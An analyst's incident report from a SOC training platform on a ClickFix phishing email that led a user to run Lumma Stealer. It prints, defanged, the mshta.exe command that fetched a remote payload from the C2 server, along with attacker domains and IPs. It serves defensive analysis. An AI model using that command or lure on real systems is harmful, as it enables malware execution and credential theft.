# SOC338 - Lumma Stealer DLL Side-Loading via ClickFix Phishing - Incident Report

**Analyst:** Stevan Mrkšić · **Platform:** LetsDefend · **Alert:** SOC338 · **EventID:** 316 · **Date:** 2025-03-13

| Field | Value |
|---|---|
| Alert name | SOC338 - Lumma Stealer - DLL Side-Loading via Click Fix Phishing |
| Severity | Critical |
| Category | Data Leakage |
| Recipient | dylan[@]letsdefend[.]io |
| Victim host | Dylan · 172.16.20.151 (source IP 172.16.17.216 in Log Management) |
| Sender (lookalike domain) | update[@]windows-update[.]site |
| SMTP relay | 132.232.40[.]201 |
| Email subject | "Upgrade your system to Windows 11 Pro for FREE" |
| Device action | Allowed (email delivered to inbox) |
| Alert trigger reason | Redirected site contains a click fix type script for Lumma Stealer distribution |
| Alert time | 2025-03-13 09:44 AM |
| **Verdict** | **True Positive - the user ran the ClickFix command; Lumma Stealer C2 reached** |

---

## 1. Alert summary

A phishing email impersonating Microsoft from a lookalike domain was delivered to Dylan's inbox. It linked to a fake Windows 11 upgrade page at hxxps://www[.]windows-update[.]site/ that used ClickFix: the user is told to press Win+R, Ctrl+V and Enter, which runs a PowerShell command the page placed on the clipboard. The command launched `mshta.exe` to fetch a remote HTA payload from a Lumma Stealer C2 server. The C2 connection was confirmed. Credentials and browser session data are presumed compromised.

---

## 2. Triage questions

**What is ClickFix?** A phishing page loads a command into the clipboard and tells the user to paste it into the Run dialog (Win+R). No file is downloaded, so attachment scanning, browser download protection and Mark-of-the-Web do not apply.

**Is this phishing or a false positive?** True positive. `windows-update[.]site` is not a Microsoft domain. VirusTotal scored the URL 11/97 malicious (phishing/fraud). Any.run confirmed the ClickFix prompt (Win+R → paste → Enter).

**Was the email delivered?** Yes. Device action `Allowed`. SMTP raw log: `update[@]windows-update[.]site → dylan[@]letsdefend[.]io`, action Allowed.

**Did Dylan interact with the link?** Yes. The proxy log shows the phishing URL loaded at 11:26 PM with HTTP 200 OK (chrome.exe, Firefox/122.0 UA, referrer hxxps://mail.letsdefend[.]io/).

**Did the malware execute and reach C2?** Yes. `mshta.exe` executed at 23:26:20 with the C2 URL as its argument, and the network action log shows a connection to 172.67.139[.]19 at the same timestamp.

---

## 3. Investigation

**3.1 Phishing email analysis**

The email arrived at 09:44 AM from `update[@]windows-update[.]site` via SMTP relay 132.232.40[.]201. The domain imitates Microsoft's update service (`windows-update[.]site` vs `windowsupdate.microsoft[.]com`). The body uses a "Before the action ends:" countdown (4 days 23 hours 59 minutes) and repeated "UPDATE NOW" buttons.

**Phishing page:** hxxps://www[.]windows-update[.]site/
- Fake Microsoft Windows 11 Pro marketing page with Microsoft branding and a 4-day countdown timer.
- VirusTotal: 11/97 malicious (phishing/fraud; BitDefender, ESET, Fortinet, Kaspersky, Sophos, SOCRadar, Webroot among others).
- Any.run: page displays "Step 1: Press and hold the Windows Key + R / Step 2: In the verification window, press Ctrl+V / Step 3: Press Enter on your keyboard to finish."

**3.2 User interaction confirmed**

Proxy log at 11:26 PM (source 172.16.17.216 → 132.232.40[.]201:443):

```
URL: hxxps://windows-update[.]site/
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:122.0) Gecko/20100101 Firefox/122.0
Referrer: hxxps://mail.letsdefend[.]io/
HTTP Status: 200 OK
Process Name: chrome.exe
```

Dylan opened the link from webmail and the page loaded.

**3.3 ClickFix execution - mshta.exe as LOLBin**

At 23:26:20 the following process was created:

```
Process:   C:\Windows\System32\mshta.exe  (PID 7284)
Parent:    C:\Windows\System32\WINDOWSPOWERSHELL\V1.0\powershell.exe
Command:   "C:\Windows\System32\mshta.exe" hxxps://overcoatpassably[.]shop/Z8UZbPyVpGfdRS/maloy.mp4
User:      EC2AMAZ-ILGVOIN\LetsDefend
```

The URL has a `.mp4` extension but is an HTA file, which `mshta.exe` executes. PowerShell was the launcher: terminal history shows three PowerShell commands at 23:26:19-23:26:32, including a hidden-window invocation (`-w 1`).

**3.4 C2 connection confirmed**

At 23:26:20 the Network Action log shows a connection to 172.67.139[.]19. Firewall raw log: process `mshta.exe`, PID 7284, `GET hxxps://overcoatpassably[.]shop/Z8UZbPyVpGfdRS/maloy.mp4`, action Allowed. Connections in the same window:

| Time | Destination | Assessment |
|---|---|---|
| 23:26:08 | 132.232.40[.]201 | Phishing page load (same IP as the SMTP relay), not C2 |
| 23:26:16 | 142.250.190[.]35 | Google; before mshta.exe started, not linked to the malware |
| 23:26:18 | 34.104.35[.]123 | Google Cloud; before mshta.exe started, not linked to the malware |
| 23:26:20 | 172.67.139[.]19 | Lumma Stealer C2 (`overcoatpassably[.]shop`) |
| 23:26:23 | 172.31.12.250 | Private internal address, not an IOC |

**3.5 Note on DLL side-loading**

The alert title names DLL side-loading. Some Lumma Stealer chains run a legitimate signed application that loads a malicious DLL from the same directory, but no side-loaded DLL appears in the case telemetry, so the technique is not mapped.

---

## 4. IOCs

| Indicator | Type | Notes |
|---|---|---|
| 132.232.40[.]201 | IPv4 / SMTP relay | Phishing email origin |
| update[@]windows-update[.]site | Email sender | Microsoft-lookalike domain |
| hxxps://www[.]windows-update[.]site/ | URL | Phishing / ClickFix page - VT 11/97 malicious |
| hxxps://overcoatpassably[.]shop/Z8UZbPyVpGfdRS/maloy.mp4 | URL | C2 - mshta.exe payload (disguised as .mp4) |
| 172.67.139[.]19 | IPv4 | C2 IP - overcoatpassably[.]shop (Cloudflare, shared - block the domain first) |
| 172.16.20.151 | IPv4 | Victim - Dylan (172.16.17.216 in firewall/proxy logs) |
| dylan[@]letsdefend[.]io | Email | Recipient - phishing target |

---

## 5. MITRE ATT&CK

| Tactic | Technique | Notes |
|---|---|---|
| Initial Access | T1566.002 - Phishing: Spearphishing Link | Email to Dylan with malicious URL *(PDF lists T1566)* |
| Execution | T1204.004 - User Execution: Malicious Copy and Paste | Dylan pasted and ran the clipboard command (Win+R → Ctrl+V → Enter) *(PDF lists T1204)* |
| Execution | T1059.001 - Command and Scripting Interpreter: PowerShell | PowerShell -w 1 launched mshta.exe *(PDF lists T1059)* |
| Defense Evasion | T1218.005 - System Binary Proxy Execution: Mshta | mshta.exe ran HTA payload from C2 *(not in PDF - added)* |
| Command & Control | T1071.001 - Application Layer Protocol: Web Protocols | HTTPS to overcoatpassably[.]shop *(not in PDF - added)* |
| Discovery | T1087.001 - Account Discovery: Local Account | Post-execution recon; command not in logs *(PDF lists T1087)* |
| Discovery | T1007 - System Service Discovery | Post-execution enumeration; command not in logs |

---

## 6. Timeline

| Time | Event |
|---|---|
| 09:44 AM | Phishing email delivered to dylan[@]letsdefend[.]io - Device action: Allowed |
| 09:44 AM | SOC338 alert fires |
| 11:26 PM (23:26:08) | Dylan visits hxxps://windows-update[.]site/ via Chrome from webmail (HTTP 200 OK) - ClickFix page loads |
| 23:26:19 | PowerShell -w 1 (hidden window) executes - ClickFix command runs |
| 23:26:20 | mshta.exe (PID 7284) fetches HTA payload from hxxps://overcoatpassably[.]shop/Z8UZbPyVpGfdRS/maloy.mp4 |
| 23:26:20 | C2 connection to 172.67.139[.]19 in network action log |
| 23:26:31 | Terminal history: `powershell.exe -Command "msht..."` (truncated) |
| 23:26:32 | Terminal history: second `PowerShell.exe -w 1 powershel...` invocation (truncated) |

---

## 7. Verdict

**True Positive - ClickFix phishing delivered, user interacted, Lumma Stealer C2 reached.**

Severity confirmed: Critical. The email was allowed through, the user ran the clipboard command, `mshta.exe` fetched and executed a remote HTA payload, and the host connected to the Lumma Stealer C2. Stored passwords, session cookies and any cryptocurrency wallets on the host must be treated as compromised.

The email gateway delivered the email without checking the link destination.

---

## 8. Containment & escalation

**Immediate:**
- Isolate Dylan's host (172.16.20.151) from the network.
- Delete the phishing email from Dylan's mailbox (Email Security tab → Delete).
- Block `windows-update[.]site` and `overcoatpassably[.]shop` at the proxy/DNS layer and 132.232.40[.]201 at the perimeter firewall. 172.67.139[.]19 is a shared Cloudflare address: block it together with the domain, not instead of it.
- Search all other hosts for connections to `windows-update[.]site` and `overcoatpassably[.]shop`.

**Credential reset:**
- Force-reset all of Dylan's credentials: domain account, browser-saved passwords, email, and any SaaS applications with active browser sessions.
- Invalidate all active web sessions for Dylan's accounts across cloud services.

**Escalation:** Escalate to Tier 2 / IR. Exfiltration likely occurred once the C2 connection was made. The scope of stolen credentials and session tokens still needs to be determined.

**Hardening:**
- Configure the email security gateway to follow and scan links at delivery time. The phishing URL was 11/97 on VirusTotal.
- Block newly registered and lookalike domains such as `windows-update[.]site` at the mail gateway and web proxy. DMARC, DKIM and SPF on the company's own domains would not have stopped this email, because it came from the attacker's own lookalike domain.
- Block outbound connections from `mshta.exe` with a Windows Firewall rule (no ASR rule covers this), and block or restrict `mshta.exe` with AppLocker or WDAC on user workstations.
- Run a ClickFix awareness session: no legitimate website asks users to press Win+R.

---

*Report part of LetsDefend SOC Analyst L2 portfolio. Analyst: Stevan Mrkšić | GitHub: slim92code*
